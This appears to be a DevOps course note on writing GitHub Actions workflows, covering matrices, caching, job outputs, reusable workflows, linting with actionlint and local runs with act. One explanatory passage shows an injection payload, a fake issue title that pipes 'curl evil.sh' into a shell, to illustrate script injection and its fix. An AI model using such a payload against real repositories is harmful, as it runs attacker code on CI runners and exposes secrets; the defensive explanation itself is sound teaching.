---
title: "GitHub Actions Workflows"
parent: "[[D06 - CI-CD]]"
order: 2
status: sub-node
difficulty: medium
aliases:
  - "GitHub Actions"
  - "Workflows"
  - "Reusable workflows"
  - "actionlint"
  - "act"
tags: [devops, ci-cd, github-actions, workflows, yaml]
category: DevOps Roadmap
verified: 2026-12-15
---

# GitHub Actions Workflows

**Parent:** [[D06 - CI-CD]] | **Track:** [[DevOps Roadmap]]

> [!info] Sub-Node
> GitHub Actions runs YAML files from `.github/workflows/` when something happens in a repository. This note writes a real CI workflow for the demo project: a test matrix, dependency caching, cancelled duplicate runs, job outputs and a reusable workflow. Every file was checked with `actionlint` and the jobs were run locally with `act`.

> [!abstract] What you will be able to do after this note
> - Read and write a workflow: triggers, jobs, steps, `runs-on`, `uses` and `run`
> - Use a matrix, `needs`, `if`, timeouts and `concurrency`
> - Pass data with expressions, contexts, `$GITHUB_OUTPUT`, `$GITHUB_ENV` and `$GITHUB_STEP_SUMMARY`
> - Cache dependencies and keep artifacts
> - Reuse logic with reusable workflows and composite actions
> - Lint workflows with `actionlint` and run them with `act`

> [!tip] Certification mapping
> | Exam | Where this note fits |
> | :--- | :--- |
> | **GitHub Actions certification** | Author and maintain workflows; consume and author actions; manage workflows in the enterprise |
> | **CKAD / CKA** | Not covered, but the same pipelines build what Kubernetes runs |

---

## 0. Set Up a Practice Area

Use the demo project from [[CI-CD Pipeline Fundamentals]]. Install the two tools (both are single Go binaries):

```bash
go install github.com/rhysd/actionlint/cmd/actionlint@latest
go install github.com/nektos/act@latest
export PATH=$PATH:~/go/bin
mkdir -p .github/workflows
```

---

## 1. Anatomy of a Workflow

> [!model] Mental model: workflows contain jobs, jobs contain steps
> A workflow file says **when** to run (triggers) and **what**: jobs. Each job gets a fresh runner and runs its steps in order; jobs run in parallel unless `needs:` orders them, and they share nothing unless you pass outputs or artifacts. A step either runs a shell command (`run:`) or calls a reusable action (`uses:`).

```layers
title: The structure of a GitHub Actions workflow
workflow | on: push, pull_request: the triggers
job: lint, job: test | each on a fresh runner, parallel unless needs: says otherwise
steps | uses: actions/checkout, run: make test: in order inside one job
```

`.github/workflows/ci.yml`:

```yaml
name: ci

on:                                  # 1. when
  push:
    branches: [main]
  pull_request:

permissions:                         # 2. what the token may do (see Securing CI-CD Pipelines)
  contents: read

concurrency:                         # 3. one run per branch; a new push cancels the old run
  group: ci-${{ github.ref }}
  cancel-in-progress: true

jobs:
  test:                              # 4. a job: one fresh runner
    runs-on: ubuntu-latest
    timeout-minutes: 10
    strategy:
      fail-fast: false
      matrix:
        python: ["3.12", "3.13"]     # 5. two copies of the job, one per version
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          persist-credentials: false
      - uses: actions/setup-python@0b93645e9fea7318ecaed2b359559ac225c90a2b # v5.3.0
        with:
          python-version: ${{ matrix.python }}
          cache: pip                 # 6. cache pip downloads, keyed by the file below
          cache-dependency-path: requirements-dev.txt
      - run: pip install -r requirements-dev.txt
      - run: make lint
      - run: make test
```

| Piece | Meaning |
| :--- | :--- |
| `on:` | Events that start the workflow. `pull_request` runs on the PR's merge commit with a read-only token |
| `jobs.<id>` | Runs on its own runner. Jobs run in parallel unless one `needs:` another |
| `runs-on:` | The runner label: `ubuntu-latest`, `ubuntu-24.04`, `windows-latest`, `macos-latest`, or labels of your self-hosted runners |
| `uses:` | Runs an action: a reusable step from a repository, pinned to a version |
| `run:` | Runs shell commands (bash on Linux runners) |
| `with:` | Inputs for an action |
| `timeout-minutes:` | Kills a hung job. The default is 360 minutes, which costs money and blocks runners |
| `strategy.matrix` | Creates one job per combination. `fail-fast: false` lets the others finish when one fails |

Actions are pinned to a full commit SHA with the version as a comment. Why, and how to keep them updated, is in [[Securing CI-CD Pipelines]].

**Practice:**

- [ ] Write `ci.yml` for your project with a two-version matrix, pip caching, `concurrency` and a timeout

---

## 2. Lint Before You Push

`actionlint` catches mistakes that GitHub only reports after you push: unknown keys, wrong expression types, typos in contexts, and shell problems (it runs `shellcheck` on `run:` blocks if installed).

```bash
actionlint
```

No output and exit code 0 means no problems. It also flags dangerous patterns:

```text
.github/workflows/bad.yml:15:35: "github.event.issue.title" is potentially untrusted. avoid using it directly in inline scripts. instead, pass it through an environment variable. [expression]
   |
15 |       - run: echo "Thanks for ${{ github.event.issue.title }}"
   |                                   ^~~~~~~~~~~~~~~~~~~~~~~~
```

Run it in an editor plugin, a pre-commit hook, and as the first job of CI.

**Practice:**

- [ ] Run `actionlint` and fix everything it reports

---

## 3. Expressions, Contexts and Passing Data

`${{ ... }}` is evaluated by GitHub **before** the step runs; the result is pasted into the YAML. Common contexts:

| Context | Examples |
| :--- | :--- |
| `github` | `github.ref`, `github.sha`, `github.event_name`, `github.repository`, `github.actor` |
| `matrix` | `matrix.python` |
| `steps` | `steps.<id>.outputs.<name>` |
| `needs` | `needs.<job>.outputs.<name>`, `needs.<job>.result` |
| `env`, `vars`, `secrets` | Environment variables, repository variables, secrets |
| `inputs` | Inputs of `workflow_dispatch` or a reusable workflow |
| `runner` | `runner.os`, `runner.temp` |

Inside a `run:` step, prefer the **environment variables** the runner already sets (`$GITHUB_SHA`, `$GITHUB_REF_NAME`, `$GITHUB_REPOSITORY`) over expressions: it is the same value and avoids injection.

Steps talk to the runner by appending to files:

```yaml
      - id: ver
        env:
          REF_NAME: ${{ github.ref_name }}
        run: echo "version=${REF_NAME#v}" >> "$GITHUB_OUTPUT"     # step output
      - run: echo "Building ${{ steps.ver.outputs.version }}"
      - run: echo "APP_ENV=staging" >> "$GITHUB_ENV"             # env for later steps
      - run: echo "### Built ${GITHUB_SHA::7}" >> "$GITHUB_STEP_SUMMARY"   # Markdown on the run page
```

To pass a value to **another job**, expose it as a job output:

```yaml
jobs:
  meta:
    runs-on: ubuntu-latest
    outputs:
      version: ${{ steps.ver.outputs.version }}
    steps:
      - id: ver
        run: echo "version=1.4.0" >> "$GITHUB_OUTPUT"
  build:
    needs: meta
    runs-on: ubuntu-latest
    steps:
      - run: echo "Version ${{ needs.meta.outputs.version }}"
```

Files go between jobs as artifacts (`actions/upload-artifact` and `actions/download-artifact`).

### Conditions

```yaml
    if: github.ref == 'refs/heads/main' && github.event_name == 'push'
```

On a step, `if: failure()` runs only when an earlier step failed (useful to upload logs); `if: always()` runs regardless; `if: success()` is the default.

**Practice:**

- [ ] Add a step that writes a line to `$GITHUB_STEP_SUMMARY`
- [ ] Pass a value from one job to another with job outputs

---

## 4. Triggers You Will Use

```yaml
on:
  push:
    branches: [main]
    tags: ["v*.*.*"]
    paths-ignore: ["docs/**", "**.md"]   # do not run CI for documentation-only changes
  pull_request:
  schedule:
    - cron: "17 3 * * 1"                 # UTC; weekly dependency or security scan
  workflow_dispatch:                     # a "Run workflow" button, with optional inputs
    inputs:
      environment:
        type: choice
        options: [staging, production]
```

> [!warning] Required checks and path filters
> If a branch protection rule requires the `ci` check and a pull request changes only Markdown, a `paths-ignore` filter means the check never runs, and the pull request waits forever. Either do not filter required workflows, or filter inside the job.

**Practice:**

- [ ] Add a `workflow_dispatch` trigger with a choice input

---

## 5. Reuse: Reusable Workflows and Composite Actions

A **reusable workflow** is a whole workflow (with jobs) that others call:

```yaml
# .github/workflows/reusable-test.yml
on:
  workflow_call:
    inputs:
      python-version:
        type: string
        default: "3.12"
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          persist-credentials: false
      - uses: actions/setup-python@0b93645e9fea7318ecaed2b359559ac225c90a2b # v5.3.0
        with:
          python-version: ${{ inputs.python-version }}
      - run: pip install -r requirements-dev.txt
      - run: make lint test
```

```yaml
# a caller
jobs:
  test:
    uses: ./.github/workflows/reusable-test.yml        # or org/repo/.github/workflows/x.yml@<sha>
    with:
      python-version: "3.12"
```

A **composite action** (`action.yml` with `runs: using: composite`) bundles *steps* that you use inside your own jobs. Rule of thumb: share a whole pipeline across many repositories with a reusable workflow; share a few steps with a composite action.

**Practice:**

- [ ] Move the test job into a reusable workflow and call it

---

## 6. Run It Locally with `act`

`act` reads the workflow and runs each job in a Docker container:

```bash
act -l                                    # list jobs
act push -W .github/workflows/ci.yml      # run the jobs a push would run
act -j test --matrix python:3.12          # one job, one matrix entry
act -s MY_TOKEN                           # prompt for a secret
```

The lab ran a container-job version of the workflow (`container: python:${{ matrix.python }}-slim`); status icons removed from the output:

```text
[local/test-1] Matrix: map[python:3.12]
[local/test-1] Run Main actions/checkout@v4
[local/test-1]   Success - Main actions/checkout@v4
[local/test-1]   | All checks passed!
[local/test-1]   Success - Main ruff check .
[local/test-1]   | 1 passed in 0.03s
[local/test-1]   Success - Main python -m pytest -q
[local/test-1] Job succeeded
```

`act` copies your working directory instead of cloning for `actions/checkout`, so uncommitted changes are included. Its default images are small: pass a larger one with `-P ubuntu-latest=<image>` when a step needs tools the small image lacks.

**Practice:**

- [ ] Run the workflow with `act` and read each step's output

---

## 7. What You Will Stumble Upon at Work

- **The workflow does not start**: the file is not on the default branch (for `schedule` and `workflow_dispatch`), the YAML is invalid, or Actions is disabled for the repository.
- **`Resource not accessible by integration`**: the `GITHUB_TOKEN` lacks a permission. Add only the one you need under `permissions:`.
- **Pull requests from forks have no secrets**: by design. Do not "fix" it with `pull_request_target` (see [[Securing CI-CD Pipelines]]).
- **`ubuntu-latest` moved** to a new Ubuntu release and a tool disappeared. Pin `ubuntu-24.04` when a job depends on the image's contents.
- **Matrix explosions**: 3 OS × 4 versions × 2 databases = 24 jobs per push. Use `include`/`exclude`, or run the full matrix only nightly.
- **Billing surprises** from macOS runners and missing timeouts.

---

## Read the Output

Real output from the lab. Work out what it means, then open the explanation. These also appear in Flashcards under *Read the output*.

> [!output] `actionlint` printed this. What is the risk, and what is the fix?
> ```text
> bad.yml:15:35: "github.event.issue.title" is potentially untrusted. avoid using it directly in inline scripts. instead, pass it through an environment variable. [expression]
> ```
> The issue title is pasted into the shell script before it runs, so a title like `"; curl evil.sh | sh; "` becomes code. Pass it through `env: TITLE: ${{ github.event.issue.title }}` and use `"$TITLE"` in the script.

> [!output] `actionlint` stopped this workflow before it was pushed. What are the two mistakes?
> ```text
> t.yml:6:23: property "python" is not defined in object type {} [expression]
> t.yml:7:3: job "deploy" needs job "tests" which does not exist in this workflow [job-needs]
> ```
> The `test` job uses `matrix.python` but defines no `strategy.matrix`, so the value would be empty. And `deploy` needs a job called `tests`, but the job is named `test`. GitHub would only report the second problem after the push, as a failed workflow.

---

## Self-Check Questions

> [!question]- 1. When are `${{ }}` expressions evaluated?
> By GitHub, before the step runs. The result is inserted into the step's text, which is why untrusted values inside `run:` are an injection risk.

> [!question]- 2. How do you run job `deploy` only after `test` and only on the main branch?
> `needs: test` and `if: github.ref == 'refs/heads/main'` on the `deploy` job.

> [!question]- 3. How does a step set an output that a later step reads?
> It appends `name=value` to the file in `$GITHUB_OUTPUT`; the step needs an `id`, and later steps read `steps.<id>.outputs.name`.

> [!question]- 4. What does `fail-fast: false` change in a matrix?
> Other matrix jobs keep running when one fails, so you see every failing combination instead of only the first.

> [!question]- 5. Reusable workflow or composite action?
> A reusable workflow shares whole jobs (with their own runners); a composite action shares steps inside your own job.

> [!question]- 6. Why set `timeout-minutes` on every job?
> The default is six hours. A hung job wastes runner capacity and money and blocks other runs.

---

## Quick Cheat Sheet

| Task | How |
| :--- | :--- |
| Lint | `actionlint` |
| List / run locally | `act -l`, `act push`, `act -j <job>` |
| Matrix | `strategy: matrix: {python: ["3.12","3.13"]}` |
| Order jobs | `needs: [lint, test]` |
| Cancel superseded runs | `concurrency: {group: ci-${{ github.ref }}, cancel-in-progress: true}` |
| Step output | `echo "k=v" >> "$GITHUB_OUTPUT"` then `steps.<id>.outputs.k` |
| Job output | `outputs:` on the job, then `needs.<job>.outputs.k` |
| Env for later steps | `echo "K=v" >> "$GITHUB_ENV"` |
| Summary | `echo "text" >> "$GITHUB_STEP_SUMMARY"` |
| Manual run | `on: workflow_dispatch` |
| Reuse | `uses: ./.github/workflows/x.yml` |

---

## Connections

- **Parent:** [[D06 - CI-CD]]
- **Before this:** [[CI-CD Pipeline Fundamentals]], [[Git for Sysadmins]]
- **Next:** [[Securing CI-CD Pipelines]]
- **Related:** [[GitLab CI & Jenkins]] (the same ideas in other syntax), [[Writing Scripts]]
- **Where this leads:** [[Building & Releasing from CI]], [[D10 - GitOps and Deployment Strategies]]
